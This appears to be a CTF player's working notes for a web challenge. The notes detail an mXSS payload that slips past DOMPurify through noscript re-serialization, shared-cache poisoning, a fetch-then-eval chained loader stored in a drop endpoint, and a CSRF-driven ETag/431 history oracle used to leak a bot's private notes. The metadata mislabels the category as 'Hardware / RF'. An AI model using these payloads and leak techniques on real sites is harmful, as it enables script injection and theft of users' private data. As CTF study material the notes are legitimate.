---
title: "Gift Wrapper (500, Web) - working notes"
description: "Target: http://136.71.2.216:6012 (nginx/1.27.5 -> Next.js studio). Author: Raven. Goal: the reviewer bot has a private Vault session holding the flag; leak it via the studio preview XSS."
published: "2026-12-27"
updated: "2026-12-27"
event: "backdoor"
category: "Hardware / RF"
kind: "field-note"
status: "solved"
tags: ["Hardware / RF", "backdoor", "Field notes", "xss"]
readingTime: 4
wordCount: 819
featured: false
sourcePath: "~/ctf/backdoor/giftwrapper/notes.md"
---

# Gift Wrapper (500, Web) - working notes

Target: http://136.71.2.216:6012 (nginx/1.27.5 -> Next.js studio). Author: Raven.
Goal: the reviewer bot has a private Vault session holding the flag; leak it via the studio preview XSS.

## Services on 136.71.2.216
- 6012 Wrapped Studio (target, Next.js, buildId j6om9xYA7oXQ3dCFF8yfp)
- 6013 Notes app = "vault" (`/health` -> {"ok":true,"service":"vault","node":"v25.2.1","maxHeaderSize":16384,"sessions":N,"notesChars":N})
- 6011 FormForge, 6014 DeskFlow, 6015 WrapVault - other challenges (6015 uses wv_session cookie)

## Studio (6012)
- /studio preview: DOMPurify then raw re-serialization inside <noscript> (dangerouslySetInnerHTML).
- mXSS CONFIRMED in Chrome: html=`<p title="</noscript><img src=x onerror=CODE>">`
  -> real <img> parsed after the noscript raw-text ends. CODE lives in a single-quoted attr:
  no raw single quotes allowed; use &quot; for JS double quotes; avoid '&' and '</noscript'.
  <script>/<iframe> in the title value are stripped by the sanitizer; <img onerror>, <svg onload>, <b> survive.
- Fragment loader variant also works (`eval(decodeURIComponent(location.hash.slice(1)))` in onerror), but inline
  code avoids depending on fragments being preserved by the bot.
- /studio mints a fresh 32-char base64url workspace token per response (#team input). Tokens are globally valid
  as /drop keys (not tied to session/IP).
- /api/report POST {url}: must be http, host cache:8080, path /studio, exactly one non-empty team param, no extra
  query params. Fragments allowed. 429 when queue full: {"error":"reviewer queue is full (120 waiting)...","queued":120,"active":8}.
  Accepted: 202 {"ok":true,"queued":true,"ahead":N,"active":N,"etaSeconds":N}.
- /drop?t=<minted token>: GET reads, POST body writes. MAX STORED VALUE = 4096 BYTES (truncation observed).
  Invalid/unminted token -> empty 400. Used as exfil channel + code storage.
- Shared cache in front of /studio: key = host|uri|team only (html param ignored; Vary ignored).
  Verified: same team different html -> HIT; Host header is part of key (we can poison host=cache:8080 via public nginx);
  browser-like Accept-Encoding/UA still HIT. TTL ~3600s; EXPIRED entries get replaced by the next request -
  NEVER request a team URL without the html payload or you cache a clean page and block re-poisoning.
- nginx request-line limit: ~8KB. A 10.5KB /studio?html=... URL -> 414. Node limit is 16384. Keep poison URLs < ~7.5KB.
- Inline payload deployment: small inline loader `fetch("/drop?t=K1").then(r=>r.text()).then(eval)` (249-char URL),
  chunks of <=3000 chars stored in chained /drop tokens (`window.__SRC__+=...; fetch(next).then(eval)`).
  WORKS in Chrome against the live studio (validated).

## Vault (6013) - the bot's notes session
- Express notes app. connect.sid signed cookie, HttpOnly, no SameSite attr (Lax default).
- POST /new (field note) adds a note; GET / lists; GET /?query=X filters by case-sensitive `note.includes(query)`.
- Note text truncated to 1024 chars. Repeated note params join with comma. /health leaks aggregates.
- Body length = 1736 + sum over matching notes of (len(note)+25). ETag = W/"<bodylen hex>-<27 char hash>".
- Sessions in MemoryStore get evicted under churn (observed). Keep the session hot.

## ETag->431 history oracle (validated locally in Chrome)
- Node maxHeaderSize = 16384 counts request line + headers. Long `&pad=PPP...` pushes near the limit.
- 2nd navigation to same URL sends If-None-Match (length +1 when body crosses 4095->4096, ETag hex 3->4 digits).
- Popup history sandwich: about:blank -> URL -> URL -> about:blank; delta=3 (no 431) vs 2 (431).
  iframes did NOT discriminate. Popup required. Chromium history.length caps at 50: reset popup at >44.
- Padding design: 3 wide notes each containing prefix+c for ALL candidates, total note length 2284 (+3*25) = 2359
  -> miss body exactly 4095; a matching flag note gives >=4096 -> 431. Per candidate-group 3 POSTs.
  Old notes can inflate sums; code computes sumFor(q) and only tests when exactly 2359.

## Reviewer bot facts (probe3, inline payload, team gw4u738x88)
Bot output: {"u":"http://cache:8080/studio?team=gw4u738x88","c":"","t":"udHHn6edoym6S6DI-aYIF6hW2gtI2cW8",
"p":{"http://vault:3000":"ok","http://vault.wrapped.local:3001":"ERR","http://vault:3001":"ERR",
"http://cache.wrapped.local:8080":"ERR"},"pop":true}
- CONFIRMED: bot's cache IS our cache (poison served), inline mXSS executes in the bot, popup allowed.
- Vault reachable at vault:3000 ONLY from the bot. Other hosts unreachable.
- No cookies on cache origin; bot page has its own minted #team token.

## Bot run 1 of final exploit (T8=gw8_QYKQrU, RES 1R3O..., cache-exfil prefix gwx8)
Logs recovered from cache teams gwx8_0..6 (base64 in textarea):
- start: href http://cache:8080/studio?team=gw8_QYKQrU, cookie "", team 1R3O..., HeadlessChrome/152
- reach: vault:3000 ok 2ms; vault.wrapped.local:3001 ERR; vault:3001 ERR
- popup: true
- cal: L=15810 at t=9.1s
- marker (3 '~' notes + q='~'): d=3 -> FAILED (no 431), run stopped at 10.9s.
Either the CSRF POSTs did not carry the bot's vault cookie (Lax+POST window), or calibration was off by 1-2 bytes,
or the injections were canceled. Next run (probe9, same T8 URL, rewritten chunks) diagnoses: 4 '~' marker notes are
injected FIRST (t=0), calibration uses a non-matching '^' query and is verified at the boundary, then q='~' returns 2
only if the markers are in the bot's session (4x761 notes -> body 4880 -> 4-hex regardless of the flag).
- /drop values have a SHORT TTL (~10-15 min, reads do not extend it); writes (re-POST) recreate values for minted tokens.
  So code chunks are kept alive by rewriting them every 2 min, and the bot also writes logs into the shared cache
  (team gwx8_k / gwx9_k) which is the durable exfil channel.

## Current exploit (probe9, submitted)
- auto.js: self-contained; calibrates pad via binary search, marker CSRF test to vault:3000, bootstrap prefix
  candidates, then wide-note extraction with a popup pool (CONC=4), injection deadline 95s, logs to a fixed
  pre-minted token via /drop (history kept <=3800 bytes).
- Deployed through chained /drop chunks (deploy.js) + inline loader; team T7=gw7K5AFPKI; RES token in /tmp/res_token4.txt.

## Open questions
- Is the bot's vault cookie fresh (<2 min) when our page runs? (Lax+POST CSRF window) - probe6 logs will show.
- Flag format/prefix.
- Bot page lifetime.
- Multiple popups allowed in bot Chrome?

## Useful tokens/files
- /tmp/res_token4.txt - probe6 exfil token
- /tmp/gw_team7.txt - probe6 team
- scratch/deploy.js - chunk deployer; scratch/auto.js - exploit; scratch/poison.sh - cache poison helper
- Local Chrome: /tmp/startchrome.sh (popup blocking + throttling disabled), CDP 127.0.0.1:9222; harnesses at 127.0.0.1:8001 (serving /tmp/harness).
